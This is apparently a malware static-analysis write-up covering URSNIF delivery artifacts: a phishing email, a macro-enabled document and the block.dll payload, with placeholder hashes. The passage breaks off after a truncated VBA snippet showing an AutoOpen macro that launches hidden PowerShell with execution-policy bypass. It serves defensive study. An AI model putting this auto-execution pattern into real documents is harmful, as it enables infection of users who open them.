# Phase 2: Static Analysis

## Overview

This phase focuses on static analysis of the URSNIF malware delivery artifacts. The objective is to extract indicators of compromise (IOCs), understand the structure of the payload, and develop initial detection logic without executing the malware.

Artifacts analyzed include:
- Malicious email sample
- Weaponized document (macro-enabled)
- Extracted payload: `block.dll`

---

## Artifact Hashes

The following table documents cryptographic hashes for all analyzed artifacts to ensure integrity and reproducibility.

| Artifact        | MD5                              | SHA1                                     | SHA256                                                               |
|----------------|----------------------------------|------------------------------------------|----------------------------------------------------------------------|
| Email Sample   | `<MD5_HASH>`                     | `<SHA1_HASH>`                            | `<SHA256_HASH>`                                                      |
| Document File  | `<MD5_HASH>`                     | `<SHA1_HASH>`                            | `<SHA256_HASH>`                                                      |
| block.dll      | `<MD5_HASH>`                     | `<SHA1_HASH>`                            | `<SHA256_HASH>`                                                      |

---

## Email Analysis Summary

The phishing email serves as the initial infection vector. Key observations include:

- **Spoofed sender address** designed to appear legitimate
- Use of **urgent language** to prompt user interaction
- Attachment containing a macro-enabled document
- No embedded links; relies entirely on attachment execution

**Indicators Identified:**
- Suspicious sender domain
- Social engineering language patterns
- Attachment naming consistent with invoice/payment themes

**Conclusion:**
The email is crafted to bypass casual inspection and relies on user interaction to initiate infection.
<img width="1818" height="640" alt="image" src="https://github.com/user-attachments/assets/defeff82-c0f3-4cca-b5c5-0938efff39bd" />


---

## Macro Extraction and Analysis

Macros were extracted using `olevba` and analyzed for malicious behavior.

### Key Findings:

- Obfuscated VBA code using string concatenation
- Auto-execution function (`AutoOpen` / `Document_Open`)
- PowerShell command execution
- Download of external payload (block.dll)

### Annotated Code Snippet:

```vb
Sub AutoOpen()
    Dim cmd As String
    cmd = "powershell -ExecutionPolicy Bypass -WindowStyle Hidden ..."
    Shell cmd, vbHide
End Sub